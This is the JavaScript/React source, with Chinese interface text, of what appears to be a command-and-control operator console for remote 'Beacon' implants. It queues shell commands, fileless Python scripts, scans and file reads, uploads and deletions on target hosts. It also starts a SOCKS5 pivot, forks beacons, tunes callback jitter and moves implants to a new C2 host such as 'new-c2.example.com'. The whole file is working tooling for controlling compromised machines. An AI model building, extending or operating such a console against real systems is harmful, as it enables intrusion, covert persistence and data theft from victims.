        else if (sub === 'stop') data = await action('proxy.stop', {})
        else data = await action('proxy.info', {})
        if (data?.status === 'approval_required') updateOutput(entry.id, `需要审批：${data.approval?.id || ''}`)
        else if (sub === 'start') updateOutput(entry.id, `SOCKS5 已启动\n监听: 0.0.0.0:${data.port}\n用户名: ${data.username}（可用 ${data.username}:<BeaconID> 指定目标 Beacon）\n密码: ${data.password}\n活动会话: ${data.active_sessions || 0}`)
        else if (sub === 'stop') updateOutput(entry.id, `SOCKS5 已停止\n端口: ${data.port}`)
        else updateOutput(entry.id, JSON.stringify(data, null, 2))
      } catch (err) { updateOutput(entry.id, err.message) } finally { setBusy(false) }
      return
    }
    try {
      const task = await action('task.create', { beacon_id: beacon.id, plugin: cmd, args })
      void trackCommandTask(entry.id, task)
    } catch (err) {
      updateOutput(entry.id, err.message)
      updateTaskStatus(entry.id, '下发失败')
    }
  }

  const stopQueue = async () => {
    setStopBusy(true); setQueueMsg('')
    try {
      const result = await action('beacon.stop_queue', { beacon_id: beacon.id })
      setQueueMsg(`已清空等待队列：${result?.cancelled_count ?? 0} 条任务；已下发任务不受影响`)
      await loadTaskHistory()
    } catch (err) { setQueueMsg(err.message) } finally { setStopBusy(false) }
  }

  const sendPython = async () => {
    const source = pyScript.trim()
    if (!source) return
    const label = `python ${pyName || 'script'}`
    const entry = { id: `py-${Date.now()}`, cmd: label, output: '正在创建脚本任务…', status: '' }
    addOutput(entry); setBusy(true)
    await recordHistory(label, 'python')
    try {
      const task = await action('script.run', { beacon_id: beacon.id, source: pyScript })
      updateOutputTaskId(entry.id, task.id)
      updateTaskStatus(entry.id, `已下发 · ${task.id}`)
      updateOutput(entry.id, '等待 Beacon 回连领取任务…')
      const done = await waitTask(task.id, state => {
        if (state.status === 'dispatched') {
          updateTaskStatus(entry.id, `Beacon 已获取任务 · ${task.id}`)
          updateOutput(entry.id, 'Beacon 正在执行脚本…')
        }
      })
      if (done.timedOut) {
        updateTaskStatus(entry.id, `等待超时 · ${done.status || 'unknown'}`)
        updateOutput(entry.id, 'Beacon 未领取任务，请检查 Beacon 是否在线或回连间隔。')
      } else {
        updateTaskStatus(entry.id, `已完成 · ${done.status || 'unknown'}`)
        updateOutput(entry.id, done.output || done.error || JSON.stringify(done.result || {}))
      }
    } catch (err) { updateOutput(entry.id, err.message) } finally { setBusy(false) }
  }
  const savePythonTemplate = async () => {
    setTemplateMsg('')
    try {
      const data = await localFetch('/api/local/templates', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ name: pyName || 'script', source: pyScript }),
      })
      if (!data.ok) throw new Error(data.error || '保存失败')
      const savedName = data.template?.name || data.file
      setTemplateMsg(`模板已保存：${savedName}`)
      setTemplateName(savedName)
      await loadTemplates()
    } catch (err) { setTemplateMsg(err.message) }
  }
  const applyTemplate = (name) => {
    const found = templates.find(item => item.name === name)
    if (!found) return
    setTemplateName(name); setPyName(found.name); setPyScript(found.source)
    setTemplateMsg(`已加载模板：${found.file}`)
  }
  const deleteTemplate = async () => {
    if (!templateName) return
    try {
      await localFetch(`/api/local/templates/${encodeURIComponent(templateName)}`, { method: 'DELETE' })
      setTemplateMsg(`已删除模板：${templateName}`); setTemplateName(''); await loadTemplates()
    } catch (err) { setTemplateMsg(err.message) }
  }
  const clearHistory = async () => {
    await localFetch('/api/local/history', { method: 'DELETE' })
    await loadHistory()
  }

  const quickModules = [
    { id: 'system', label: '系统', items: [
      { label: '系统信息', command: 'sysinfo', description: '获取系统名称、内核版本和架构信息。', params: [] },
      { label: '进程列表', command: 'ps', description: '列出当前主机上的进程。', params: [] },
      { label: '网络连接', command: 'netstat', description: '列出当前网络连接和监听端口。', params: [] },
      { label: '当前目录', command: 'pwd', description: '显示 Beacon 当前工作目录。', params: [] },
      { label: '当前用户', command: 'whoami', description: '显示 Beacon 运行用户。', params: [] },
      { label: '环境变量', command: 'env', description: '显示当前进程环境变量。', params: [] },
    ] },
    { id: 'files', label: '文件', items: [
      { label: '列出目录', command: 'ls', description: '列出目录下的文件、权限、大小和修改时间。', params: [
        { key: 'path', label: '目录路径', hint: '要列出的绝对或相对目录，例如 /tmp。', default: path || '.' },
      ], build: v => `ls ${shellQuote(v.path || path || '.')}` },
      { label: '文件查找', command: 'find', description: '按通配符查找目录中的文件。', params: [
        { key: 'path', label: '搜索目录', hint: '从哪个目录开始查找。', default: path || '.' },
        { key: 'pattern', label: '文件匹配', hint: '通配符或模式，例如 *.log。', default: '*' },
      ], build: v => `find ${shellQuote(v.path || path || '.')} ${shellQuote(v.pattern || '*')}` },
      { label: '文本搜索', command: 'grep', description: '在目录中搜索包含指定文本的文件。', params: [
        { key: 'path', label: '搜索目录', hint: '搜索范围目录。', default: path || '.' },
        { key: 'pattern', label: '搜索文本', hint: '要匹配的文本或正则，例如 root。', default: 'root' },
      ], build: v => `grep ${shellQuote(v.path || path || '.')} ${shellQuote(v.pattern || 'root')}` },
      { label: '读取文件', command: 'cat', description: '读取文本文件内容，超大文件会被传输限制截断。', params: [
        { key: 'path', label: '文件路径', hint: '要读取的完整文件路径，例如 /etc/hosts。', default: '' },
      ], build: v => `cat ${shellQuote(v.path || '')}` },
      { label: '读取文件尾部', command: 'tail', description: '显示文件最后若干行。', params: [
        { key: 'path', label: '文件路径', hint: '要查看的文件路径。', default: '' },
        { key: 'lines', label: '显示行数', hint: '默认 20 行。', default: '20', type: 'number' },
      ], build: v => `tail ${shellQuote(v.path || '')} ${Number(v.lines || 20)}` },
    ] },
    { id: 'network', label: '网络', items: [
      { label: '主机存活', command: 'ping', description: '对目标主机进行连通性探测。', params: [
        { key: 'host', label: '目标主机 / IP', hint: '例如 192.168.1.1 或 example.com。', default: '127.0.0.1' },
      ], build: v => `ping ${shellQuote(v.host || '127.0.0.1')}` },
      { label: '端口扫描', command: 'nmap', description: '扫描目标主机的端口范围。', params: [
        { key: 'host', label: '目标主机 / IP', hint: '要扫描的主机名或 IP。', default: '127.0.0.1' },
        { key: 'ports', label: '端口范围', hint: '例如 1-1024 或 22,80,443。', default: '1-1024' },
      ], build: v => `nmap ${shellQuote(v.host || '127.0.0.1')} ${shellQuote(v.ports || '1-1024')}` },
      { label: '常用端口', command: 'nmap', description: '扫描 22/80/443/445/3389 等常用端口。', params: [
        { key: 'host', label: '目标主机 / IP', hint: '要扫描的主机名或 IP。', default: '127.0.0.1' },
      ], build: v => `nmap ${shellQuote(v.host || '127.0.0.1')} 22,80,443,445,3389` },
    ] },
    { id: 'tools', label: '工具', items: [
      { label: beacon.platform === 'windows' ? 'PowerShell 命令' : 'Bash 命令', command: 'exec', description: '在目标主机执行一条系统命令。', params: [
        { key: 'command', label: 'Shell 命令', hint: '原样传递给目标系统 shell，例如 id 或 whoami。', default: beacon.platform === 'windows' ? 'whoami' : 'id' },
      ], build: v => `exec ${v.command || (beacon.platform === 'windows' ? 'whoami' : 'id')}` },
      { label: '磁盘使用', command: 'df', description: '查看磁盘空间使用情况。', params: [
        { key: 'path', label: '磁盘路径', hint: '要查询的挂载点或路径。', default: '/' },
      ], build: v => `df ${shellQuote(v.path || '/')}` },
      { label: '内存信息', command: 'free', description: '查看系统内存使用情况。', params: [] },
      { label: '当前目录', command: 'pwd', description: '显示 Beacon 当前工作目录。', params: [] },
      { label: '运行中任务', command: 'tasks', description: '查看当前 Beacon 正在执行的任务列表。', params: [] },
      { label: '终止运行任务', command: 'killtask', description: '强制终止指定的正在运行任务。', params: [
        { key: 'task_id', label: '任务 ID', hint: '从“运行中任务”结果中复制的 task_... ID。', default: '' },
      ], build: v => `killtask ${shellQuote(v.task_id || '')}` },
      { label: '回连参数设置', command: 'settings', description: '按需修改快端、慢端、当前间隔、抖动、聚合和并发；留空的参数保持原值。', params: [
        { key: 'min', label: '快端 --min (s)', hint: '最短轮询间隔，例如 3。', default: '', type: 'number' },
        { key: 'max', label: '慢端 --max (s)', hint: '空闲时最长轮询间隔，例如 30。', default: '', type: 'number' },
        { key: 'current', label: '当前 --current (s)', hint: '立即生效的当前轮询间隔。', default: '', type: 'number' },
        { key: 'jitter', label: '抖动 --jitter', hint: '0 到 0.9 之间的抖动比例。', default: '', type: 'number' },
        { key: 'finish', label: '聚合 --finish (s)', hint: '结果聚合等待时间。', default: '', type: 'number' },
        { key: 'concurrency', label: '并发 --concurrency', hint: '最大并发任务数，1 到 64。', default: '', type: 'number' },
      ], build: v => {
        const parts = ['settings']
        for (const key of ['min', 'max', 'current', 'jitter', 'finish', 'concurrency']) {
          if (String(v[key] ?? '').trim() !== '') parts.push(`--${key} ${Number(v[key])}`)
        }
        return parts.join(' ')
      } },
      { label: '协议升级', command: 'upgrade', description: '切换回连 IP/URL、端口和协议，可附带新 Token 与密钥。', params: [
        { key: 'url', label: 'URL（可选）', hint: '例如 https://new-c2.example.com。填写后优先使用 URL 主机和端口。', default: '' },
        { key: 'host', label: 'IP / 主机（可选）', hint: '没有 URL 时填写目标 IP 或主机名。', default: '' },
        { key: 'port', label: '端口', hint: '新监听器端口。', default: '', type: 'number' },
        { key: 'protocol', label: '协议', hint: 'udp / tcp / http / https / dns。', default: 'tcp' },
        { key: 'token', label: '新 Token（可选）', hint: '目标载荷的 payload_token；不填保持当前值。', default: '' },
        { key: 'key', label: '新密钥（可选）', hint: '32 字节密钥的 Base64；不填保持当前值。', default: '' },
      ], build: v => {
        const parts = ['upgrade']
        if (String(v.url || '').trim()) parts.push(`--url ${shellQuote(v.url)}`)
        else if (String(v.host || '').trim()) parts.push(`--host ${shellQuote(v.host)}`)
        if (String(v.port || '').trim()) parts.push(`--port ${Number(v.port)}`)
        if (String(v.protocol || '').trim()) parts.push(`--protocol ${shellQuote(v.protocol)}`)
        if (String(v.token || '').trim()) parts.push(`--token ${shellQuote(v.token)}`)
        if (String(v.key || '').trim()) parts.push(`--key ${shellQuote(v.key)}`)
        return parts.join(' ')
      } },
      { label: '独立 Fork', command: 'fork', description: '派生一个参数完全相同的独立 Beacon 进程；两个进程互不依赖。', params: [] },
    ] },
    { id: 'proxy', label: '代理', items: [
      { label: '启动 SOCKS5', command: 'proxy start', description: '在服务端启动按需 SOCKS5 网关，并设置强制用户名/密码认证。', params: [
        { key: 'proxyPort', label: 'SOCKS5 端口', hint: '服务端监听端口，默认 1080。', default: '1080', type: 'number' },
        { key: 'proxyUser', label: '用户名', hint: '必须填写，默认 socks；可写成 socks:<BeaconID> 指定目标。', default: 'socks', type: 'text' },
        { key: 'proxyPass', label: '密码', hint: '必须填写，连接代理时必须提供。', default: '', type: 'text' },
      ], build: v => `proxy start ${Number(v.proxyPort || 1080)} ${shellQuote(v.proxyUser || '')} ${shellQuote(v.proxyPass || '')}` },
      { label: '代理状态', command: 'proxy info', description: '查看当前 SOCKS5 网关状态。', params: [] },
      { label: '停止代理', command: 'proxy stop', description: '停止 SOCKS5 网关。', params: [] },
    ] },
  ]
  const allQuickItems = quickModules.flatMap(module => module.items.map(item => ({ ...item, moduleLabel: module.label })))
  const filteredQuickItems = allQuickItems.filter(item => `${item.label} ${item.command} ${item.description}`.toLowerCase().includes(quickSearch.trim().toLowerCase()))
  const openQuick = (item) => {
    const defaults = {}
    for (const param of item.params || []) defaults[param.key] = param.default ?? ''
    if (!item.params || item.params.length === 0) {
      setQuickDialog(null)
      setTab('terminal')
      setInput(item.command)
      runCommand(item.command)
      return
    }
    setQuickDialog(item)
    setQuickValues(defaults)
  }
  const quickCommand = quickDialog ? (quickDialog.build ? quickDialog.build(quickValues) : quickDialog.command) : ''
  const executeQuick = () => {
    if (!quickDialog) return
    const cmdline = quickDialog.build ? quickDialog.build(quickValues) : quickDialog.command
    setQuickDialog(null)
    setTab('terminal')
    setInput(cmdline)
    runCommand(cmdline)
  }
  const treeRows = useMemo(() => {
    const rows = []
    const walk = (items, depth) => {
      for (const item of items || []) {
        rows.push({ ...item, _depth: depth })
        if (item.kind === 'dir' && expandedDirs[item.path] && fileChildren[item.path]) {
          walk(fileChildren[item.path], depth + 1)
        }
      }
    }
    walk(entries, 0)
    return rows
  }, [entries, fileChildren, expandedDirs])

  const visibleHistory = historyEntries.slice(0, 40)

  const controlPanel = (<>
    <Panel title="Beacon 信息与回连设置" eyebrow="BEACON CONTROL" className="beacon-info-panel" right={<button className="ghost" onClick={loadBeaconInfo}>刷新信息</button>}>
      <div className="beacon-info-grid">
        <div><span>Beacon ID</span><code>{beaconInfo.id}</code></div>
        <div><span>平台 / 协议</span><strong>{beaconInfo.platform} / {beaconInfo.protocol}</strong></div>
        <div><span>用户</span><strong>{beaconInfo.username || '—'}</strong></div>
        <div><span>回连 IP</span><strong>{beaconInfo.remote_ip || beaconInfo.client_ip || '—'}</strong></div>
        <div><span>Python</span><strong>{beaconInfo.python_version || '—'}</strong></div>
        <div><span>当前目录</span><code>{beaconInfo.cwd || '—'}</code></div>
        <div><span>状态</span><strong><Status status={beaconInfo.status} /></strong></div>
        <div><span>移除次数</span><strong>{beaconInfo.reactivation_count || 0}</strong></div>
        <div><span>最近恢复</span><strong>{beaconInfo.last_reactivated_at || '—'}</strong></div>
        <div><span>监听器</span><code>{beaconInfo.listener_id || '—'}</code></div>
        <div><span>载荷</span><code>{beaconInfo.payload_id || '—'}</code></div>
        <div><span>首次上线</span><strong>{beaconInfo.first_seen || '—'}</strong></div>
        <div><span>最后心跳</span><strong>{beaconInfo.last_seen || '—'}</strong></div>
        <div><span>当前心跳间隔</span><strong>{beaconInfo.heartbeat_interval != null ? `${Math.round(beaconInfo.heartbeat_interval)}s` : '—'}</strong></div>
        <div><span>快端 / 慢端</span><strong>{beaconInfo.heartbeat_fast ?? '—'}s / {beaconInfo.heartbeat_slow ?? '—'}s</strong></div>
        <div><span>抖动 / 结果聚合</span><strong>{beaconInfo.heartbeat_jitter ?? '—'} / {beaconInfo.result_finish_delay ?? '—'}s</strong></div>
        <div><span>最大并发任务</span><strong>{beaconInfo.max_concurrent_tasks ?? '—'}</strong></div>
        <div><span>空闲轮数</span><strong>{beaconInfo.heartbeat_idle_rounds ?? 0}</strong></div>
        <div><span>累计下发</span><strong>{beaconInfo.heartbeat_dispatch_total ?? 0}</strong></div>
        <div><span>连续失败</span><strong>{beaconInfo.heartbeat_failures ?? 0}</strong></div>
        <div><span>下次回连</span><strong>{beaconInfo.next_poll_at ? `${Math.max(0, Math.round(beaconInfo.next_poll_at - Date.now() / 1000))}s` : '—'}</strong></div>
      </div>
      <div className="beacon-settings-row">
        <label>快端(s)<input type="number" step="0.5" value={beaconSettings.fast_interval} onChange={e => updateBeaconSetting('fast_interval', e.target.value)} /></label>
        <label>慢端(s)<input type="number" step="1" value={beaconSettings.slow_interval} onChange={e => updateBeaconSetting('slow_interval', e.target.value)} /></label>
        <label>当前(s)<input type="number" step="0.5" value={beaconSettings.current_interval} onChange={e => updateBeaconSetting('current_interval', e.target.value)} /></label>
        <label>抖动<input type="number" step="0.05" min="0" max="0.9" value={beaconSettings.jitter} onChange={e => updateBeaconSetting('jitter', e.target.value)} /></label>
        <label>聚合(s)<input type="number" step="0.5" value={beaconSettings.finish_delay} onChange={e => updateBeaconSetting('finish_delay', e.target.value)} /></label>
        <label>并发<input type="number" step="1" min="1" max="64" value={beaconSettings.max_concurrent_tasks} onChange={e => updateBeaconSetting('max_concurrent_tasks', e.target.value)} /></label>
        <button className="primary" onClick={saveBeaconSettings}>应用 Beacon 设置</button>
      </div>
      {settingsMsg && <div className="hint">{settingsMsg}</div>}
      <div className="beacon-protocol-row protocol-upgrade-form">
        <label>协议<select value={upgradeForm.protocol} onChange={e => setUpgradeForm(prev => ({ ...prev, protocol: e.target.value }))}><option value="udp">UDP</option><option value="tcp">TCP</option><option value="http">HTTP</option><option value="https">HTTPS</option><option value="dns">DNS</option></select></label>
        <label>目标 IP / URL<input value={upgradeForm.target} onChange={e => setUpgradeForm(prev => ({ ...prev, target: e.target.value }))} placeholder="192.0.2.10 或 tcp://host:9001" /></label>
        <label>端口<input type="number" value={upgradeForm.port} onChange={e => setUpgradeForm(prev => ({ ...prev, port: e.target.value }))} placeholder="URL 已带端口可留空" /></label>
        <label>新 Token（可选）<input value={upgradeForm.token} onChange={e => setUpgradeForm(prev => ({ ...prev, token: e.target.value }))} placeholder="留空保持当前 Token" /></label>
        <label>新密钥（可选）<input value={upgradeForm.key} onChange={e => setUpgradeForm(prev => ({ ...prev, key: e.target.value }))} placeholder="Base64 32字节，留空保持当前密钥" /></label>
        <button className="ghost" onClick={upgradeProtocol}>升级协议</button>
        <div className="hint protocol-hint">支持 IP 或 URL；升级会通过 upgrade 插件先在服务端完成密钥握手，再切换回连目标。</div>
        {protocolMsg && <span className="hint protocol-msg">{protocolMsg}</span>}
      </div>
    </Panel>
    <Panel title="Beacon 备注" eyebrow="TARGET NOTES" className="beacon-note-panel">
      <div className="beacon-note-editor">
        <textarea value={beaconNote} onChange={e => { setBeaconNote(e.target.value); setNoteDirty(true) }} placeholder="记录这个 Beacon 是什么主机、什么业务、什么用途、注意事项……" />
        <div className="modal-actions"><span className="hint">{noteDirty ? '有未保存修改' : noteMsg || '备注保存在服务端文件数据库'}</span><button className="primary" onClick={saveBeaconNote}>保存备注</button></div>
      </div>
    </Panel>
    <Panel title="当前排队命令" eyebrow="SERVER EXECUTION QUEUE" className="beacon-queue-panel" right={<div className="quick-buttons"><span className="micro">{taskHistory.filter(task => task.status === 'queued').length} QUEUED</span><button className="ghost danger" onClick={stopQueue} disabled={stopBusy}>急停清空队列</button></div>}>
      <div className="beacon-queue-list">{taskHistory.filter(task => task.status === 'queued').map(task => <div className="beacon-queue-row" key={task.id}><div><strong>{task.display || task.plugin}</strong><small>{task.id} · {task.created_at?.slice(5, 19) || ''}</small></div><pre>{JSON.stringify(task.args || {}, null, 2)}</pre></div>)}{!taskHistory.filter(task => task.status === 'queued').length && <div className="empty">当前没有等待下发的命令</div>}{queueMsg && <div className="hint">{queueMsg}</div>}</div>
    </Panel>
  </>)

  const liveTaskIds = new Set(outputs.map(item => item.taskId).filter(Boolean))
  const serverHistoryEntries = taskHistory.filter(task => !liveTaskIds.has(task.id)).map(task => ({
    id: `history-${task.id}`,
    cmd: task.display || task.plugin || task.id,
    output: task.error || task.output || (task.status === 'queued' ? '等待 Beacon 领取任务…' : `任务状态：${task.status}`),
    status: `${task.auto_sequence ? 'AUTO · ' : ''}${String(task.status || 'unknown').toUpperCase()} · ${task.created_at?.slice(5, 16) || ''}`,
    history: true,
  }))
  const terminalEntries = [...serverHistoryEntries, ...outputs]
  const terminalNearBottom = (element, threshold = 32) => !!element && element.scrollHeight - element.scrollTop - element.clientHeight <= threshold
  const onTerminalScroll = (event) => {
    const element = event.currentTarget
    const top = element.scrollTop
    if (top < terminalScrollRef.current.top - 1) terminalScrollRef.current.follow = false
    else if (terminalNearBottom(element)) terminalScrollRef.current.follow = true
    terminalScrollRef.current.top = top
  }
  useLayoutEffect(() => {
    if (tab !== 'terminal') return
    const element = terminalRef.current
    if (!element) return
    if (terminalScrollRef.current.follow) {
      element.scrollTop = element.scrollHeight
      terminalScrollRef.current.top = element.scrollTop
    } else {
      element.scrollTop = terminalScrollRef.current.top
    }
    return () => { if (terminalRef.current) terminalScrollRef.current.top = terminalRef.current.scrollTop }
  }, [tab])
  useEffect(() => {
    if (tab !== 'terminal') return
    const element = terminalRef.current
    if (!element) return
    const followBottom = () => {
      if (!terminalScrollRef.current.follow) return
      requestAnimationFrame(() => {
        if (terminalRef.current && terminalScrollRef.current.follow) {
          terminalRef.current.scrollTop = terminalRef.current.scrollHeight
          terminalScrollRef.current.top = terminalRef.current.scrollTop
        }
      })
    }
    followBottom()
    const observer = new MutationObserver(followBottom)
    observer.observe(element, { childList: true, subtree: true, characterData: true })
    return () => observer.disconnect()
  }, [tab])

  return <div className="page beacon-page">
    <header className="page-head"><div><button className="link" onClick={onBack}>← 返回</button><div className="eyebrow">BEACON WORKSPACE</div><h1>{beacon.hostname}<span>_</span></h1><p>{beacon.id} · {beacon.platform} · {beacon.protocol} · {beacon.username} · 回连IP {beacon.remote_ip || beacon.client_ip || '—'}</p></div><Status status={beacon.status} /></header>
    {beaconInfo.status !== 'online' && <Banner text="Beacon 当前离线：任务不会立即执行。请等待心跳恢复后再下发，或重新生成载荷上线。" tone="error" />}
    <div className="workspace-tabs"><button className={tab === 'terminal' ? 'active' : ''} onClick={() => setTab('terminal')}>⌘ 命令界面</button><button className={tab === 'files' ? 'active' : ''} onClick={() => setTab('files')}>▤ 文件编辑界面</button><button className={tab === 'control' ? 'active' : ''} onClick={() => setTab('control')}>◈ Beacon 控制</button></div>
    {tab === 'terminal' ? <div className="command-workspace">
      <div className="command-main">
        <Panel title="命令终端" eyebrow="EXECUTION" right={<span className="micro">{beacon.protocol} · {beacon.platform}</span>} className="terminal-panel">
          <LineFilter entries={outputs} filter={filter} setFilter={setFilter} nextFilter={nextFilter} setNextFilter={setNextFilter} />
          <div className="terminal" ref={terminalRef} onScroll={onTerminalScroll}>{terminalEntries.map(entry => <div key={entry.id} className={`terminal-entry ${entry.history ? 'history-entry' : ''}`}><div className="cmdline"><span>{entry.history ? '↺' : 'λ'}</span><code>{entry.cmd}</code></div>{entry.status && <div className="task-status">{entry.status}</div>}<pre>{displayOutput(entry)}</pre></div>)}{parallelTaskCount > 0 && <div className="terminal-entry"><div className="cmdline"><span>◌</span><code>并行任务 {parallelTaskCount} 个执行中…</code></div></div>}</div>
          <div className="cmd-input-wrap">
            {showSuggest && suggestions.length > 0 && <div className="suggestions">{suggestions.map(s => <button key={s} onClick={() => { setInput(s + ' '); setShowSuggest(false) }}>{s}</button>)}</div>}
            <div className="cmd-input"><span>λ</span><input value={input} placeholder="输入命令，如 ls /tmp、ps、exec id、cd /tmp、proxy start 1080" onChange={e => { setInput(e.target.value); setShowSuggest(true); setHistoryIndex(-1) }} onKeyDown={e => { if (e.key === 'Enter') { runCommand(); setHistoryIndex(-1) } if (e.key === 'ArrowUp') { e.preventDefault(); const next = Math.min(history.length - 1, historyIndex + 1); if (history[next] !== undefined) { setHistoryIndex(next); setInput(history[next]) } } if (e.key === 'ArrowDown') { e.preventDefault(); const next = Math.max(-1, historyIndex - 1); setHistoryIndex(next); setInput(next >= 0 ? history[next] : '') } if (e.key === 'Tab' && suggestions[0]) { e.preventDefault(); setInput(suggestions[0] + ' ') } }} /><button className="primary" onClick={() => runCommand()} disabled={busy}>执行</button><button className="ghost danger" onClick={stopQueue} disabled={stopBusy}>急停</button></div>
            <div className="hint">Tab 补全 · ↑/↓ 本地命令历史 · 支持连续下发并行任务{parallelTaskCount > 0 ? ` · 并行执行中 ${parallelTaskCount}` : ''} · 正则筛选仅影响显示{queueMsg && <span className="queue-stop-msg"> · {queueMsg}</span>}</div>
          </div>
        </Panel>
        <Panel title="Python 脚本下发" eyebrow="LOCAL PYTHON CLIENT" right={<span className="micro">脚本不落目标磁盘</span>} className="python-panel">
          <div className="script-toolbar"><input value={pyName} onChange={e => setPyName(e.target.value)} placeholder="模板名称" /><select value={templateName} onChange={e => { setTemplateName(e.target.value); if (e.target.value) applyTemplate(e.target.value) }}><option value="">选择本地模板</option>{templates.map(item => <option key={item.name} value={item.name}>{item.name}</option>)}</select><button className="ghost" onClick={deleteTemplate} disabled={!templateName}>删除模板</button></div>
          <PythonEditor value={pyScript} onChange={setPyScript} className="python-editor-syntax" height="280px" />
          <div className="modal-actions"><button className="ghost" onClick={savePythonTemplate}>保存为本地模板</button><button className="primary" onClick={sendPython} disabled={busy}>下发 Python 脚本</button></div>
          {templateMsg && <div className="hint">{templateMsg}</div>}
        </Panel>
      </div>
      <div className="command-side">
        <Panel title="快速操作" eyebrow="ALL COMMANDS" className="quick-panel" right={<span className="micro">{filteredQuickItems.length} CMDS</span>}>
          <div className="quick-search"><input value={quickSearch} onChange={e => setQuickSearch(e.target.value)} placeholder="搜索命令 / 功能，例如：文件、进程、端口、killtask…" /></div>
          <div className="quick-all-list">{filteredQuickItems.map(item => <button key={`${item.moduleLabel}:${item.label}`} className="quick-all-row" onClick={() => openQuick(item)}><span className="quick-category">{item.moduleLabel}</span><strong>{item.label}</strong><code>{item.command}</code></button>)}{!filteredQuickItems.length && <div className="empty">没有匹配的快速操作</div>}</div>
        </Panel>
        <Panel title="命令历史" eyebrow="LOCAL FILE HISTORY" className="history-panel" right={<button className="ghost" onClick={clearHistory}>清空</button>}>
          <div className="history-list">{visibleHistory.map(item => <div className="history-row" key={item.id}><button className="history-select" onClick={() => { setInput(item.command); setTab('terminal') }}><span>{item.ts?.slice(5, 16)}</span><code>{item.command}</code><small>{item.kind}</small></button><button className="history-replay" onClick={() => runCommand(item.command)} disabled={busy}>↻ 再次下发</button></div>)}{!visibleHistory.length && <div className="empty">暂无本地历史</div>}</div>
          <div className="hint">历史保存在本地客户端：<code>clients/local_data/history/</code>，每条命令一个 JSON 文件。</div>
        </Panel>
      </div>
    </div> : tab === 'files' ? <>
      <div className="file-edit-workspace">
      <Panel title="文件浏览器" eyebrow="DIRECTORY" className="file-panel" right={<div className="quick-buttons"><button className="ghost" onClick={openCreateFile} disabled={busy}>＋ 新建文件</button><label className="file-upload">上传<input type="file" onChange={e => { const file = e.target.files?.[0]; e.target.value = ''; uploadToTarget(file) }} /></label><button className="ghost danger" onClick={openDeleteFile} disabled={!selectedFile?.path || busy}>删除</button><button className="ghost" onClick={() => loadDir(path)} disabled={busy}>刷新</button></div>}>
        <div className="path-row"><button className="ghost" onClick={() => loadDir(path === '/' ? '/' : path.split('/').slice(0, -1).join('/') || '/')}>↑</button><input value={path} onChange={e => setPath(e.target.value)} onKeyDown={e => e.key === 'Enter' && loadDir(path)} /><button className="ghost" onClick={() => loadDir(path)}>打开</button></div>
        <div className="file-list-head"><span></span><span>权限</span><span>用户</span><span>用户组</span><span>名称</span><span>大小</span><span>修改时间</span></div>
        <div className="file-list">{treeRows.map(entry => <button key={entry.path || entry.name} className={`file-row ${selectedFile?.path === entry.path ? 'active' : ''}`} title={`完整名称：${entry.name}\n路径：${entry.path || entry.name}\n类型：${entry.kind}\n权限：${entry.mode || '—'}\n用户/组：${entry.owner ?? entry.uid ?? '—'} / ${entry.group ?? entry.gid ?? '—'}\n大小：${entry.kind === 'dir' ? 'DIR' : `${entry.size} B`}\n修改时间：${entry.mtime || '—'}`} aria-label={`${entry.name} ${entry.path || ''}`} style={{ paddingLeft: `${15 + entry._depth * 20}px` }} onClick={() => entry.kind === 'dir' ? toggleDir(entry) : openFile(entry)}><span className="file-expander">{entry.kind === 'dir' ? (expandedDirs[entry.path] ? '▾' : '▸') : '·'}</span><span className="file-mode">{entry.mode || '—'}</span><span className="file-owner">{entry.owner ?? entry.uid ?? '—'}</span><span className="file-group">{entry.group ?? entry.gid ?? '—'}</span><span className="file-name" title={`完整名称：${entry.name}\n路径：${entry.path || entry.name}\n类型：${entry.kind}\n权限：${entry.mode || '—'}\n用户/组：${entry.owner ?? entry.uid ?? '—'} / ${entry.group ?? entry.gid ?? '—'}\n大小：${entry.kind === 'dir' ? 'DIR' : `${entry.size} B`}\n修改时间：${entry.mtime || '—'}`}>{entry.name}</span><span className="file-size">{entry.kind === 'dir' ? 'DIR' : `${entry.size} B`}</span><span className="file-time">{entry.mtime?.slice(5, 16) || '—'}</span></button>)}{!treeRows.length && <div className="empty">目录为空或尚未加载</div>}</div>
        {fileMsg && <div className="hint">{fileMsg}</div>}
      </Panel>
      <Panel title={selectedFile ? selectedFile.path : '文件查看 / 编辑'} eyebrow="FILE EDITOR" className="file-editor-panel" right={selectedFile ? <div className="quick-buttons"><button className={fileMode === 'view' ? 'primary' : 'ghost'} onClick={() => setFileMode('view')}>查看</button><button className={fileMode === 'edit' ? 'primary' : 'ghost'} onClick={() => setFileMode('edit')} disabled={selectedFile.binary}>编辑</button><button className="ghost" onClick={downloadSelected} disabled={!selectedFile.path || busy}>下载</button></div> : null}>
        {selectedFile ? <>
          <div className="file-meta"><span title={selectedFile.path}>路径：{selectedFile.path}</span><span>{selectedFile.binary ? 'BINARY' : 'TEXT'}</span><span>{selectedFile.text?.length || 0} chars</span>{fileMode === 'edit' && <span className="warn">编辑模式</span>}</div>
          {fileMode === 'edit' ? <textarea className="file-editor" value={fileEdit} onChange={e => setFileEdit(e.target.value)} spellCheck={false} /> : <pre className="file-viewer">{selectedFile.binary ? `[binary]\n${(selectedFile.content_b64 || '').slice(0, 4000)}` : selectedFile.text}</pre>}
          {fileMode === 'edit' && <div className="modal-actions"><button className="ghost" onClick={() => { setFileEdit(selectedFile.text); setFileMode('view') }}>取消</button><button className="primary" onClick={saveSelectedFile} disabled={busy}>保存到目标</button></div>}
        </> : <div className="empty">在左侧选择文件查看或编辑。</div>}
        {fileMsg && <div className="hint">{fileMsg}</div>}
      </Panel>
      </div>
      {deleteFileOpen && <div className="modal-back"><div className="modal file-delete-modal"><div className="modal-head"><div><div className="eyebrow">DELETE REMOTE FILE</div><h2>删除文件</h2><p className="micro">删除后不可恢复，请确认目标路径。</p></div><button className="ghost" onClick={() => setDeleteFileOpen(false)} disabled={deleteFileBusy}>关闭</button></div><div className="file-delete-body"><span>目标路径</span><code>{selectedFile?.path || '—'}</code><p className="caution">该操作会直接在当前 Beacon 上删除目标文件。</p></div><div className="modal-actions"><button className="ghost" onClick={() => setDeleteFileOpen(false)} disabled={deleteFileBusy}>取消</button><button className="ghost danger" onClick={deleteSelectedFile} disabled={deleteFileBusy}>{deleteFileBusy ? '删除中…' : '确认删除'}</button></div></div></div>}
